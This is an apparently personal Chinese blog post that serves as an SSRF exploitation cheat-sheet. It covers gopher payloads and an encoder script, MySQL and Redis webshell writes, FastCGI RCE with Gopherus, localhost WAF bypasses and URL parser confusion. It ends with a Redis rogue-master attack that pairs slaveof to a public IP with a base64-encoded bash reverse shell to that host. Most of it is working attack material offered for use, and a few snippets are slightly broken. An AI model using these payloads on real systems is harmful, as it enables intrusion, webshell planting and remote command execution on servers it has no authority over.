---
title: SSRF服务端请求伪造
published: 2026-12-19
description: '以子之矛，攻子之盾'
image: ''
tags: [SSRF, PHP, Java, Python, Perl, MySQL, Redis]
category: 'Web安全'
draft: false 
lang: ''
---

# SSRF

## 什么是SSRF

> SSRF(Server-Side Request Forgery)服务端请求伪造是一种攻击者构造形成由服务端发起请求的一个安全漏洞,它将一个可以发起网络请求的服务当作跳板来攻击其他服务。一般情况下，SSRF攻击的目标是从外网无法访问的内部系统。

## SSRF出现点

服务端存在网络资源请求,且请求参数可以被用户修改.

1. 从远程服务器请求资源(图片代下载)
2. 转码服务
3. 在线翻译
4. 未公开的api实现以及其他调用URL的功能
5. 数据库内置功能
6. Webmail收取其他邮箱邮件(pop3,imap,smtp)
7. 文件处理，编码处理，属性处理(xmlrpc.xml)

## SSRF相关函数

| 函数名              | 作用                                                         |
| ------------------- | ------------------------------------------------------------ |
| file_get_contents() | 将整个文件或一个url所指向的文件读入一个字符串中。            |
| readfile()          | 输出一个文件的内容。                                         |
| fsockopen()         | 打开一个网络连接或者一个Unix 套接字连接。                    |
| curl_exec()         | 初始化一个新的会话，返回一个cURL句柄，供curl_setopt()，curl_exec()和curl_close() 函数使用。 |
| fopen()             | 打开一个文件文件或者 URL。                                   |
| parse_url()         | http://xxxx@fake 访问到http://xxxx/@fake                     |

## SSRF相关协议

在phpinfo()中curl可以查看支持的协议
 `dict, file, ftp, ftps, gopher, http, https, imap, imaps, ldap, ldaps, pop3, pop3s, rtmp, rtsp, smtp, smtps, telnet, tftp`

| 协议   | 作用                   |
| ------ | ---------------------- |
| http   | 文件读取、端口扫描     |
| dict   | 端口扫描               |
| file   | 文件读取               |
| gopher | 构造数据包，扩展攻击面 |

## 内网探测

读取/etc/hosts（Debian为/etc/hostname）或/proc/net/arp文件，获取内网IP的C段地址，使用Burp Suite的Intruder进行C段嗅探扫描，可以发现内网IP，方便我们后续的攻击。

## gopher

### gopher协议

gopher协议默认端口为70，gopher会自动吞掉路径参数的第一个字符，我们一般用`_`来当占位符

利用方式：`url=gopher://ip:port/_二次url编码的数据包`（服务端会自动对我们的payload进行解码，所以需要编码两次）

### HTTP请求

```http
GET /路径参数等 HTTP/1.1
Host: 内网IP:端口
Connection: close
```

保留请求空行

```http
POST /路径参数等 HTTP/1.1
Host: 内网IP:端口
Content-Length: 数据包请求体的长度
Content-Type: application/x-www-form-urlencoded
Connection: close

请求体内容
POST /?a=1 HTTP/1.1
Host: 172.73.23.100:80
Content-Length: 3
Content-Type: application/x-www-form-urlencoded
Connection: close
X-Forwarded-For: 127.0.0.1
Referer: bolean.club

b=1
```

对数据包进行url编码，调整回车换行
 二次url编码，通过gopher协议发送数据包

payload：

```python
/?url=gopher://172.73.23.100:80/_POST%2520/%253Fa%253D1%2520HTTP/1.1%250D%250AHost%253A%2520172.73.23.100%253A80%250D%250AContent-Length%253A%25203%250D%250AContent-Type%253A%2520application/x-www-form-urlencoded%250D%250AConnection%253A%2520close%250D%250AX-Forwarded-For%253A%2520127.0.0.1%250D%250AReferer%253A%2520bolean.club%250D%250A%250D%250Ab%253D1
```

payload编码器

```python
import argparse            
import re            
from urllib.parse import quote, unquote            


def get_data(paylaod_path):            
    new_file=open(paylaod_path,'r')            
    return new_file.read().encode()            
def encode_url(data):            
    encodeurl=quote(quote(data)) ##URL编码            
    return encodeurl            


def parse_payload_host(payload_path):            
    payload_data=get_data(payload_path).decode()            
    host_pattern=re.search('\nHOST:\s+(.*)\n',payload_data,re.I) ##解析host字段            
    return host_pattern.groups()[0]            


def create_gopher(target_url,payload_path):            
    host=parse_payload_host(payload_path)            
    ssrf_url="%sgopher://%s/_"%(target_url,host)            
    payload_data=get_data(payload_path)            
    encode_url(payload_data)            
    result_payload=ssrf_url+encode_url(payload_data)            
    print(result_payload)            


def ssrf_file_encode():            
    # 创建解析步骤            
    parser = argparse.ArgumentParser(description='ssrf 利用工具')       
    parser.add_argument('-f',"--file", required=True,help='需要编码的payload文件地址')            
    parser.add_argument('-t',"--target", required=True,help='ssrf漏洞地址')            
    # 解析参数步骤            
    args = parser.parse_args()            
    payload_file=args.file            
    target_url=args.target            
    create_gopher(target_url,payload_file)            


if __name__ == '__main__':            
    ssrf_file_encode()    
```

### 无密码MySQL

MySQL中`secure_file_priv`默认为NULL，若将`secure_file_priv`改为空值，则可无限制进行文件写入

> 修改 `my.cnf` 文件，在 `[mysqld]` 块下，如果没有 `secure_file_priv` 则新增
>  指定目录：`secure_file_priv=/path/to/data`
>  不限目录：`secure_file_priv=`
>  禁止操作：`secure_file_priv=NULL`

```mysql
select "<?php @eval($_GET['a']); ?>" into outfile "/var/www/html/shell.php"
```

写入日志

```mysql
set global general_log=on; 
set global general_log_file='/var/www/html/hack.php';
select '<?php eval($_POST[0]) ?>';select sleep(10);select '';select sleep(10);
```

使用工具Gopherus

`python gopherus.py --exploit mysql`
 输入用户名root和要执行的查询语句，写webshell

### Redis

很多情况下内网会存在root权限的Redis服务，可以用gopher协议通过SSRF攻击Redis

使用工具Gopherus
 `python gopherus.py --exploit redis`
 选择反弹shell或webshell
 可以不用输入，Gopherus会生成默认的webshell，以cmd为参数

redis写webshell方法：

```php
set test "<?php eval($_POST[0]);?>"
config set dir /var/www/html/
config set dbfilename shell.php
save
```

### FastCGI

PHP-FPM非授权访问漏洞，PHP-FPM默认监听9000端口
 注入环境变量实现rce

```sh
python gopherus.py --exploit fastcgi
/var/www/html/index.php                 //已知存在的php文件
echo PD9waHAgZXZhbCgkX1BPU1Rbd2hvYW1pXSk7Pz4 | base64 -d > /var/www/html/shell.php
```

也可以用ftp被动模式
 https://tttang.com/archive/1775/
 https://www.leavesongs.com/PENETRATION/fastcgi-and-php-fpm.html

## 常见waf绕过方法

### 本地IP表示方法

```python
http://localhost
http://locⒶlhost
http://127.0.0.1
http://0x7f.0.0.1
http://0177.0.0.1
http://127.1
http://0.0.0.0
http://0
http://7F000001 # 16进制
http://2130706433 # ⼗进制
http://127.0.0.1.nip.io/
http://①②⑦.⓪.⓪.①/flag.php http://[0:0:0:0:0:ffff:127.0.0.1]/flag.php 
http://127。0。0。1/flag.php 
http://[::]:80/flag.php 
http://xxxxxx@127.0.0.1
```

### 短链接

网上可以搜到很多短网址生成器，可以绕过长度限制

> 百度短地址 [http://dwz.cn/](https://link.zhihu.com/?target=http%3A//dwz.cn/)
>
> 新浪短地址：[http://www.sina.lt/ ](https://link.zhihu.com/?target=http%3A//www.sina.lt/)或者[ http://dwz.wailian.work/](https://link.zhihu.com/?target=http%3A//dwz.wailian.work/)
>
> 站长工具短链接：[http://tool.chinaz.com/tools/dwz.aspx](https://link.zhihu.com/?target=http%3A//tool.chinaz.com/tools/dwz.aspx)
>
> FT12短链接：[http://www.ft12.com/](https://link.zhihu.com/?target=http%3A//www.ft12.com/)
>
> SUO网址缩短：[http://suo.im/](https://link.zhihu.com/?target=http%3A//suo.im/)
>
> MRW短链接：[http://mrw.so/](https://link.zhihu.com/?target=http%3A//mrw.so/)

### xip.io

xip.io 是一个公开的DNS 解析站，用于提供内网DNS 解析

> ⚠️ 原图缺失（`image-20220422010524619.png`，旧 Typora 本地路径），待补

### 302跳转

在自己的服务器上写一个页面a.php

```php
<?php
header("Location:http://127.0.0.1/flag.php"); 
return redirect("http://127.0.0.1")
```

然后让靶机访问该页面

### DNS重绑定

在http://ceye.io/注册一个账号，让子域名解析到本地地址127.0.0.1即可

让靶机访问http://r.xxxxxx.ceye.io/flag.php

> 参考资料[[翻译\] 利用DNS重绑定攻击专用网络-外文翻译-看雪论坛-安全社区|安全招聘|bbs.pediy.com](https://bbs.pediy.com/thread-230047.htm)

## 请求走私

https://www.blackhat.com/docs/us-17/thursday/us-17-Tsai-A-New-Era-Of-SSRF-Exploiting-URL-Parser-In-Trending-Programming-Languages.pdf

### python

```r
http://1.1.1.1 &@2.2.2.2# @3.3.3.3/
urllib2 httplib:1.1.1.1
requests:2.2.2.2
urllib:3.3.3.3
```

### PHP

```r
http://127.0.0.1:123:80
readfile:123
parse_url:80

http://foo#@evil.com
parse_url:foo
readfile:evil.com
```

### Perl

```r
http://127.0.0.1:123:80
LWP:123
URI:80
```

### cURL/libcurl

```r
http://foo@127.0.0.1 @google.com
cURL/libcurl:127.0.0.1
PHP parse_url
NodeJS URL
Go net/url
Perl URI
Ruby addressable:google.com
```

## Python

利用urllib的urlopen()

### python2

```python
urllib.urlopen().read() # 读⽂件 
urllib.urlopen('local_file:///etc/passwd').read() 
urllib.urlopen('local-file:///etc/passwd').read()
```

### python3

```python
urllib.request.urlopen(http://[a.baidu.com]).read() 
urllib.request.urlopen(<http://[a.baidu.com]>).read() 
urllib.request.urlopen(<URL:http://[a.baidu.com]>).read()
```

reqeusts访问的host中允许url编码，端⼝号前⾯允许加0

## Java

### 协议

从`import sun.net.www.protocol`可以看到，支持以下协议

```
file ftp mailto http https jar netdoc
```

能发起网络请求的类

- HttpClient
- [Request](http://hc.apache.org/httpcomponents-client-ga/fluent-hc/apidocs/org/apache/http/client/fluent/Request.html) (对HttpClient封装后的类)
- HttpURLConnection
- URLConnection
- URL
- okhttp

只支持http/https：

```
HttpURLConnection
HttpClient
Request
okhttp
```

获取网页内容

```java
Request.Get(url).execute().returnContent().toString();
```

漏洞点

```java
/* 第一种情况
 * Request类
 */
Request.Get(url).execute()

/* 第二种情况
 * URL类的openStream
 */
 URL u;
 int length;
 byte[] bytes = new byte[1024];
 u = new URL(url);
 inputStream = u.openStream();

/* 第三种情况
 * HttpClient
 */
String url = "http://127.0.0.1";
CloseableHttpClient client = HttpClients.createDefault();
HttpGet httpGet = new HttpGet(url);
HttpResponse httpResponse;
try {
    // 该行代码发起网络请求
    httpResponse = client.execute(httpGet);

/* 第四种情况
 * URLConnection和HttpURLConnection
 */
URLConnection urlConnection = url.openConnection();
HttpURLConnection urlConnection = url.openConnection();
```

## redis

获取redis密码
 读取`/etc/redis.conf`

爆破密码

```python
dict://127.0.0.1:6379/auth:123123
```

### 主从复制

从机和主机保持⼀致性，slave从master上同步数据
 redis4.0起允许和php⼀样使⽤c语⾔编写相应的扩展于是乎我们就可以⽤C写⼀个执⾏系统命令的扩展

攻击者开⼀个恶意的redis作为master，受害者作为slave

master上写了⼀个恶意的so扩展⽂件，通过FULLSYNC将这个恶意so扩展同步给受害者，受害者执⾏hack.so加载so扩展，可以执⾏系统命令

https://github.com/Dliv3/redis-rogue-server
 `python3 redis-rogue-server.py--server-only`

直接攻击
 https://github.com/n0b0dyCN/redis-rogue-server
 https://github.com/Ridter/redis-rce

交互式shell

```sh
config set dir /tmp/ 
config set dbfilename exp.so 
slaveof 101.132.237.224 21000 
module load /tmp/exp.so 
system.exec 'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMDEuMTMyLjIzNy4yMjQvMTIzNTggMD4mMQ== |base64 -d|bash'
```
